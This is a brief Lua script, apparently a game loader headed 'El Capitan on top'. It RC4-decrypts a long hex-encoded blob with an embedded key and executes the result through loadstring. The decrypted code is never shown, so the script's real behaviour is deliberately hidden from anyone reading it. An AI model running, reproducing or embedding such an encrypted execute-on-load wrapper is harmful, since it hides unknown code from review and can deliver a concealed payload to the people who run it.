--[[ ⚓ El Capitan on top ]]
local k="028dc1905744b3db4b8d22cc4cd407094681a3c435f2283b03dacb45fa75f0aa"
local d="eb0dd5e0bcb49c9bd1d9fd9610e59607139bc289631aac90f8b42f142bfb9f5ca20bb141987bc06911d40fd48435e3ba13dcbca4f82de20a51b4602de2099c6818403d8a2a766a8b57789a66fcc6e9144f73d02f748892c72db2050642a0a19f212a1d51a2791caaaa7b1b0cbe56fa9ad7343788bc841d53203d924ff48272c287e52c582ed748df53acb20bdc3f03ec0d0d06085019f85bfbc66cde04114c106271bfd8f26484cb23102973137932c7a8773c49d3bdf56edb03e52d4644d2a9e2efc1707dda1faa2143c241b3b96f93bfacbfcb09c038041d9d96d46cd926f8f61f2aa6d427d1a736f594aa512526e6b839a24d7ec8ea54ec3d1687cb8fb9637ba71a046e72734687ec472e59aef7cf4e2388bf6b8a51e1af8d7fec2910a4ac882fb3ab54e91a2914412e6d6cc4fac51475682a90a9ae67a56ab957507ddbcbd14dd2ab96f1780b7b7c13526ccdeeed3db3213a07f4b9e096290efeddd64d693b4eed8e9c94b4edc017bdc16a3587d962c5fe7c70ad1802c62c25e1ca039008fad8af5724aa6835490530f55af3cd37162ee9c2b0a801de2a47c3bfea2316b4ca8393061030f61890d2dabadd07d294eee42351e039729b89d6b94011e58ab850dd9c8392eb82451f04c46bb350a513a79e6f6ebfd29cf972d76cb7bac95fcd6eaa0840c141cad0da145fb5e738f42c3f7e93fde4486ccd281040c40d6cdde6d8305818a712bf1593897f5742b39ec345967d5969583c0c6158358d60a2933fdb494af5c92a8329db427a264457b6fff2b4a283e45b04d916afe031098902b22ee5d90aa947905bc424ca890355edacd6380f454c9b42fe8b8dfeecfc096cd193499a619ed879d8b8dd8662d9b8f93f"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
